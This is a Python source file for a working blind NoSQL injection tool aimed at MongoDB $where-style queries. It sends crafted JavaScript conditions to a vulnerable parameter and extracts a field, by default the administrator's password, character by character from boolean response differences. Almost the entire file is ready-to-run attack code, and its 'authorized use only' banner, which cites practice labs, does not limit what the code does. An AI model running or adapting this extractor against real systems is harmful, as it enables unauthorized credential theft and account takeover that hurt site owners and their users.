#!/usr/bin/env python3
"""
nosql_extract.py - Blind NoSQL (MongoDB) data extractor.

Extracts a field value (e.g. a user's password) one character at a time by
injecting server-side JavaScript conditions into a vulnerable parameter and
observing a boolean difference in the response.

Technique: syntax injection into a string parameter that ends up inside a
MongoDB $where / server-side JS query, e.g.:

    <prefix>' && this.<field>[0]=='a

The server supplies the closing quote. A TRUE condition returns the target
record; a FALSE condition does not.

-------------------------------------------------------------------------------
AUTHORIZED USE ONLY. Run this only against systems you own or have explicit
written permission to test (e.g. PortSwigger Web Security Academy labs).
Unauthorized use may be illegal.
-------------------------------------------------------------------------------
"""

import argparse
import string
import sys

import requests


def build_parser():
    p = argparse.ArgumentParser(
        description="Blind NoSQL data extractor (char-by-char via JS injection).",
        epilog="AUTHORIZED USE ONLY. Test only systems you have permission to test.",
    )
    p.add_argument("--url", required=True,
                   help="Target base URL, e.g. https://target.example.net")
    p.add_argument("--endpoint", default="/user/lookup",
                   help="Injectable endpoint path (default: /user/lookup)")
    p.add_argument("--param", default="user",
                   help="Injectable query parameter (default: user)")
    p.add_argument("--prefix", default="administrator",
                   help="Known value before the injection, usually the target "
                        "username (default: administrator)")
    p.add_argument("--field", default="password",
                   help="Document field to extract (default: password)")
    p.add_argument("--true-marker",
                   help="String present in the response when a condition is "
                        "TRUE. Defaults to the value of --prefix.")
    p.add_argument("--cookie",
                   help="Session cookie value, if the endpoint needs auth "
                        "(sent as the 'session' cookie).")
    p.add_argument("--charset", default=string.ascii_lowercase,
                   help="Characters to try per position "
                        "(default: lowercase a-z).")
    p.add_argument("--max-length", type=int, default=100,
                   help="Upper bound when searching for the value length.")
    p.add_argument("--timeout", type=float, default=15.0,
                   help="Per-request timeout in seconds (default: 15).")
    return p


class Extractor:
    def __init__(self, args):
        self.args = args
        self.true_marker = args.true_marker or args.prefix
        self.session = requests.Session()
        if args.cookie:
            self.session.cookies.set("session", args.cookie)

    def condition(self, payload):
        """Inject `payload` into the parameter and return True if the server's
        boolean condition evaluated to TRUE."""
        try:
            r = self.session.get(
                f"{self.args.url}{self.args.endpoint}",
                params={self.args.param: payload},
                timeout=self.args.timeout,
            )
        except requests.RequestException as e:
            sys.exit(f"[!] Request failed: {e}")
        return self.true_marker in r.text

    def confirm(self):
        pfx, field = self.args.prefix, self.args.field
        if not self.condition(f"{pfx}' && '1'=='1"):
            sys.exit("[!] Injection not confirmed. Check --url/--prefix/--true-marker.")
        if self.condition(f"{pfx}' && '1'=='2"):
            sys.exit("[!] Detection broken: a FALSE condition still looks TRUE.")
        print("[*] Injection confirmed.")

    def find_length(self):
        pfx, field = self.args.prefix, self.args.field
        for n in range(1, self.args.max_length):
            if self.condition(f"{pfx}' && this.{field}.length=={n} || 'a'=='b"):
                print(f"[*] {field} length = {n}")
                return n
        sys.exit("[!] Could not determine length.")

    def extract(self, length):
        pfx, field = self.args.prefix, self.args.field
        value = ""
        for i in range(length):
            for ch in self.args.charset:
                if self.condition(f"{pfx}' && this.{field}[{i}]=='{ch}"):
                    value += ch
                    print(f"[+] {value}")
                    break
            else:
                print(f"[!] No match at position {i} (charset too small?).")
                break
        return value

    def run(self):
        self.confirm()
        length = self.find_length()
        value = self.extract(length)
        print(f"\n[+] {self.args.field} = {value}")


def main():
    args = build_parser().parse_args()
    Extractor(args).run()


if __name__ == "__main__":
    main()
